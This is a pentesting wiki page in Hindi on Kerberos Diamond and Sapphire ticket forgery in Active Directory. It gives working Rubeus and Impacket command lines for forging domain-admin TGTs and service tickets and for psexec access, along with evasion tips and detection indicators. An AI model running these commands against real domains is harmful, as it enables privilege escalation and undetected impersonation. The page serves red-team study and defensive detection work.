# <span class="translation-source-anchor" id="diamond-ticket"></span>डायमंड टिकट

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="diamond-ticket-1"></span>डायमंड टिकट

**सुनहरे टिकट की तरह**, डायमंड टिकट एक TGT है जिसका उपयोग **किसी भी उपयोगकर्ता के रूप में किसी भी सेवा तक पहुँचने** के लिए किया जा सकता है। गोल्डन टिकट पूरी तरह ऑफ़लाइन बनाया जाता है, उस डोमेन के krbtgt हैश से एन्क्रिप्ट किया जाता है, और फिर उपयोग के लिए लॉगऑन सत्र में डाल दिया जाता है। चूँकि डोमेन नियंत्रक यह ट्रैक नहीं करते कि उन्होंने (या किसी ने) कौन-से TGT वैध रूप से जारी किए हैं, इसलिए वे अपने ही krbtgt हैश से एन्क्रिप्ट किए गए TGT को खुशी-खुशी स्वीकार कर लेते हैं।<sup>[[1]](#references)</sup>

गोल्डन टिकटों के उपयोग का पता लगाने के लिए दो आम तकनीकें हैं:

- ऐसे TGS-REQ खोजें जिनके अनुरूप कोई AS-REQ न हो।
- ऐसे TGT खोजें जिनमें असामान्य मान हों, जैसे Mimikatz का डिफ़ॉल्ट 10 साल का जीवनकाल।

**डायमंड टिकट** , **किसी DC द्वारा जारी किए गए वैध TGT के फ़ील्ड संशोधित करके** बनाया जाता है। यह **TGT** का **अनुरोध** करके, उसे डोमेन के krbtgt हैश से **डिक्रिप्ट** करके, टिकट के वांछित फ़ील्ड **संशोधित** करके, फिर उसे **दोबारा एन्क्रिप्ट करके** किया जाता है। इससे गोल्डन टिकट की **ऊपर बताई गई दो कमियाँ दूर हो जाती हैं** , क्योंकि:<sup>[[1]](#references)</sup>

- TGS-REQ से पहले AS-REQ होगा।
- TGT किसी DC द्वारा जारी किया गया था, जिसका अर्थ है कि उसमें डोमेन की Kerberos नीति के सभी सही विवरण होंगे। हालाँकि गोल्डन टिकट में इन्हें सटीक रूप से बनाया जा सकता है, लेकिन यह अधिक जटिल है और इसमें गलतियाँ होने की संभावना रहती है।

### <span class="translation-source-anchor" id="requirements--workflow"></span>आवश्यकताएँ और कार्यप्रवाह

- **क्रिप्टोग्राफ़िक सामग्री**: TGT को डिक्रिप्ट और फिर से साइन करने के लिए krbtgt AES256 कुंजी (अधिमानतः) या NTLM हैश।
- **वैध TGT ब्लॉब**: `/tgtdeleg`, `asktgt`, `s4u` से प्राप्त करें, या मेमोरी से टिकट एक्सपोर्ट करके प्राप्त करें।
- **संदर्भ डेटा**: लक्षित उपयोगकर्ता RID, समूह RIDs/SIDs और (वैकल्पिक रूप से) LDAP से प्राप्त PAC विशेषताएँ।
- **सेवा कुंजियाँ** (केवल तभी, यदि आप सेवा टिकट फिर से बनाना चाहते हैं): जिस सेवा SPN का रूप धारण करना है, उसकी AES कुंजी।

1. AS-REQ के ज़रिए किसी भी नियंत्रित उपयोगकर्ता के लिए TGT प्राप्त करें (Rubeus `/tgtdeleg` सुविधाजनक है, क्योंकि यह क्लाइंट को क्रेडेंशियल के बिना Kerberos GSS-API प्रक्रिया करने के लिए बाध्य करता है)।
2. लौटाए गए TGT को krbtgt कुंजी से डिक्रिप्ट करें और PAC विशेषताएँ (उपयोगकर्ता, समूह, लॉगऑन जानकारी, SIDs, डिवाइस क्लेम आदि) पैच करें।
3. उसी krbtgt कुंजी से टिकट को फिर से एन्क्रिप्ट/साइन करें और उसे मौजूदा लॉगऑन सत्र में इंजेक्ट करें (`kerberos::ptt`, `Rubeus.exe ptt`...)।
4. वैकल्पिक रूप से, नेटवर्क पर गुप्त बने रहने के लिए एक वैध TGT ब्लॉब और लक्षित सेवा कुंजी देकर सेवा टिकट पर भी यही प्रक्रिया दोहराएँ।

### <span class="translation-source-anchor" id="updated-rubeus-tradecraft-2024"></span>Rubeus की अद्यतन तकनीक (2024+)

Huntress के हालिया काम ने Rubeus के भीतर `diamond` कार्रवाई को आधुनिक बनाया है। इसके लिए `/ldap` और `/opsec` वाले सुधार शामिल किए गए, जो पहले केवल गोल्डन/सिल्वर टिकटों के लिए उपलब्ध थे। `/ldap` अब LDAP से क्वेरी करके **और** SYSVOL माउंट करके, खाते/समूह की विशेषताएँ और Kerberos/पासवर्ड नीति (जैसे, `GptTmpl.inf`) निकालता है और वास्तविक PAC संदर्भ प्राप्त करता है, जबकि `/opsec` दो चरणों वाला प्रीऑथ एक्सचेंज करके और केवल AES तथा यथार्थवादी KDCOptions लागू करके AS-REQ/AS-REP प्रवाह को Windows के अनुरूप बनाता है। इससे अनुपस्थित PAC फ़ील्ड या नीति से मेल न खाने वाली वैधता-अवधियों जैसे स्पष्ट संकेत काफ़ी कम हो जाते हैं।<sup>[[3]](#references)</sup>

```powershell
# Query RID/context data (PowerView/SharpView/AD modules all work)
Get-DomainUser -Identity <username> -Properties objectsid | Select-Object samaccountname,objectsid

# Craft a high-fidelity diamond TGT and inject it
./Rubeus.exe diamond /tgtdeleg \
  /ticketuser:svc_sql /ticketuserid:1109 \
  /groups:512,519 \
  /krbkey:<KRBTGT_AES256_KEY> \
  /ldap /ldapuser:MARVEL\loki /ldappassword:Mischief$ \
  /opsec /nowrap
```

- `/ldap` (वैकल्पिक रूप से `/ldapuser` और `/ldappassword` के साथ) लक्ष्य उपयोगकर्ता के PAC नीति डेटा की हूबहू प्रतिलिपि बनाने के लिए AD और SYSVOL से क्वेरी करता है।
- `/opsec` Windows-जैसा AS-REQ पुनः प्रयास करता है, शोर पैदा करने वाले फ़्लैग शून्य करता है और AES256 तक सीमित रहता है।
- `/tgtdeleg` पीड़ित के क्लियरटेक्स्ट पासवर्ड या NTLM/AES कुंजी को छुए बिना भी डिक्रिप्ट किया जा सकने वाला TGT लौटाता है।

### <span class="translation-source-anchor" id="service-ticket-recutting"></span>सेवा टिकट का पुनर्निर्माण

Rubeus के उसी अपडेट में TGS ब्लॉब पर डायमंड तकनीक लागू करने की क्षमता जोड़ी गई। `diamond` को **base64-एन्कोड किया हुआ TGT** (`asktgt`, `/tgtdeleg` या पहले से फ़र्ज़ी बनाए गए TGT से), **सेवा SPN** और **सेवा AES कुंजी** देकर, आप KDC से संपर्क किए बिना वास्तविक-जैसे सेवा टिकट बना सकते हैं—यानी अधिक गुप्त सिल्वर टिकट।<sup>[[3]](#references)</sup>

```powershell
./Rubeus.exe diamond \
  /ticket:<BASE64_TGT_OR_KRB-CRED> \
  /service:cifs/dc01.lab.local \
  /servicekey:<AES256_SERVICE_KEY> \
  /ticketuser:svc_sql /ticketuserid:1109 \
  /ldap /opsec /nowrap
```

यह वर्कफ़्लो तब आदर्श है जब आपके पास पहले से किसी सेवा खाते की कुंजी का नियंत्रण हो (जैसे, `lsadump::lsa /inject` या `secretsdump.py` से निकाली गई) और आप बिना कोई नया AS/TGS ट्रैफ़िक भेजे, AD नीति, समय-सीमा और PAC डेटा से पूरी तरह मेल खाने वाला एक बार का TGS बनाना चाहते हों।<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="sapphire-style-pac-swaps-2025"></span>सैफ़ायर-शैली के PAC अदला-बदली (2025)

एक नया रूप, जिसे कभी-कभी **सैफ़ायर टिकट** कहा जाता है, डायमंड के "असली TGT" आधार को **S4U2self+U2U** के साथ मिलाकर विशेषाधिकार-प्राप्त PAC चुराता है और उसे आपके अपने TGT में डाल देता है। अतिरिक्त SID गढ़ने के बजाय, आप उच्च विशेषाधिकार वाले उपयोगकर्ता के लिए U2U S4U2self टिकट का अनुरोध करते हैं, जिसमें `sname` कम विशेषाधिकार वाले अनुरोधकर्ता को लक्षित करता है; KRB_TGS_REQ में अनुरोधकर्ता का TGT `additional-tickets` में शामिल होता है और `ENC-TKT-IN-SKEY` सेट होता है, जिससे सेवा टिकट को उस उपयोगकर्ता की कुंजी से डिक्रिप्ट किया जा सकता है। इसके बाद आप विशेषाधिकार-प्राप्त PAC निकालकर, krbtgt कुंजी से दोबारा हस्ताक्षर करने से पहले उसे अपने वैध TGT में जोड़ देते हैं।<sup>[[2]](#references)[[5]](#references)</sup>

Impacket के `ticketer.py` में अब `-impersonate` + `-request` के ज़रिए सैफ़ायर समर्थन शामिल है (KDC के साथ लाइव आदान-प्रदान):<sup>[[2]](#references)[[5]](#references)</sup>

```bash
python3 ticketer.py -request -impersonate 'DAuser' \
  -domain 'lab.local' -user 'lowpriv' -password 'Passw0rd!' \
  -aesKey '<krbtgt_aes256>' -domain-sid 'S-1-5-21-111-222-333'
# inject resulting .ccache
export KRB5CCNAME=lowpriv.ccache
python3 psexec.py lab.local/DAuser@dc.lab.local -k -no-pass
```

- `-impersonate` उपयोगकर्ता नाम या SID स्वीकार करता है; `-request` के लिए लाइव उपयोगकर्ता क्रेडेंशियल और टिकट डिक्रिप्ट/पैच करने हेतु krbtgt कुंजी सामग्री (AES/NTLM) आवश्यक है।

इस वैरिएंट का उपयोग करते समय ध्यान देने योग्य मुख्य OPSEC संकेत:<sup>[[5]](#references)</sup>

- TGS-REQ में `ENC-TKT-IN-SKEY` और `additional-tickets` (पीड़ित का TGT) होंगे—जो सामान्य ट्रैफ़िक में दुर्लभ है।
- `sname` अक्सर अनुरोध करने वाले उपयोगकर्ता के बराबर होता है (स्व-सेवा पहुँच), और Event ID 4769 में कॉलर तथा लक्ष्य एक ही SPN/उपयोगकर्ता के रूप में दिखाई देते हैं।
- एक ही क्लाइंट कंप्यूटर, लेकिन अलग-अलग CNAMES (कम विशेषाधिकार वाला अनुरोधकर्ता बनाम विशेषाधिकार-प्राप्त PAC का स्वामी) वाली 4768/4769 प्रविष्टियों की जोड़ी मिलने की अपेक्षा रखें।

### <span class="translation-source-anchor" id="opsec--detection-notes"></span>OPSEC और पहचान संबंधी टिप्पणियाँ

- शिकारी की पारंपरिक जाँच-युक्तियाँ (AS के बिना TGS, दस साल की वैधता-अवधियाँ) गोल्डन टिकटों पर अब भी लागू होती हैं, लेकिन डायमंड टिकट मुख्यतः तब सामने आते हैं जब **PAC की सामग्री या समूह मैपिंग असंभव लगे**। PAC के हर फ़ील्ड (लॉगऑन घंटे, उपयोगकर्ता प्रोफ़ाइल पथ, डिवाइस ID) को भरें, ताकि स्वचालित तुलनाएँ तुरंत फ़र्ज़ीवाड़े का पता न लगा लें।<sup>[[3]](#references)</sup>
- **समूहों/RID की संख्या ज़रूरत से ज़्यादा न बढ़ाएँ**। अगर आपको केवल `512` (Domain Admins) और `519` (Enterprise Admins) चाहिए, तो वहीं रुकें और सुनिश्चित करें कि लक्ष्य खाता AD में अन्य जगहों पर भी विश्वसनीय रूप से इन समूहों का सदस्य हो। बहुत अधिक `ExtraSids` संदेह पैदा करते हैं।
- सैफ़ायर-शैली के स्वैप U2U फ़िंगरप्रिंट छोड़ते हैं: `ENC-TKT-IN-SKEY` + `additional-tickets` के साथ ऐसा `sname` जो 4769 में किसी उपयोगकर्ता (अक्सर अनुरोधकर्ता) की ओर संकेत करता है, और इसके बाद जाली टिकट से उत्पन्न 4624 लॉगऑन। केवल no-AS-REQ अंतरालों पर ध्यान देने के बजाय इन फ़ील्ड को सहसंबंधित करें।<sup>[[5]](#references)</sup>
- Microsoft ने CVE-2026-20833 के कारण **RC4 सेवा टिकट जारी करने** की प्रक्रिया को चरणबद्ध तरीके से बंद करना शुरू कर दिया है; KDC पर केवल AES एटाइप लागू करने से डोमेन अधिक सुरक्षित होता है और यह डायमंड/सैफ़ायर टूलिंग के अनुरूप भी है (/opsec पहले से ही AES लागू करता है)। जाली PAC में RC4 मिलाना समय के साथ ज़्यादा स्पष्ट रूप से दिखाई देगा।<sup>[[6]](#references)</sup>
- Splunk का Security Content प्रोजेक्ट डायमंड टिकटों के लिए अटैक-रेंज टेलीमेट्री के साथ-साथ *Windows Domain Admin Impersonation Indicator* जैसी डिटेक्शन भी वितरित करता है, जो असामान्य Event ID 4768/4769/4624 क्रमों और PAC समूह परिवर्तनों का सहसंबंध करती है। उस डेटासेट को फिर से चलाने (या ऊपर दिए गए कमांड से अपना डेटासेट बनाने) से T1558.001 के लिए SOC कवरेज को मान्य करने में मदद मिलती है और साथ ही आपको बच निकलने के लिए ठोस अलर्ट लॉजिक भी मिलता है।<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Palo Alto Unit 42 – कीमती रत्न: Kerberos हमलों की नई पीढ़ी (2022)](https://unit42.paloaltonetworks.com/next-gen-kerberos-attacks/)
- [2] [Core Security – Impacket: हमें टिकटों के साथ खेलना पसंद है (2023)](https://www.coresecurity.com/core-labs/articles/impacket-we-love-playing-tickets)
- [3] [Huntress – Kerberos डायमंड टिकट को फिर से गढ़ना (2025)](https://www.huntress.com/blog/recutting-the-kerberos-diamond-ticket)
- [4] [Splunk Security Content – डायमंड टिकट हमले का डेटा और डिटेक्शन (2023)](https://research.splunk.com/attack_data/be469518-9d2d-4ebb-b839-12683cd18a7c/)
- [5] [Хабр – драгоценностей का छाया पक्ष: Diamond & Sapphire Ticket (2025)](https://habr.com/ru/articles/891620/)
- [6] [Microsoft – CVE-2026-20833 के लिए RC4 सेवा टिकट लागू करना](https://support.microsoft.com/en-us/topic/how-to-manage-kerberos-kdc-usage-of-rc4-for-service-account-ticket-issuance-changes-related-to-cve-2026-20833-1ebcda33-720a-4da8-93c1-b0496e1910dc)

{{#include ../../banners/hacktricks-training.md}}
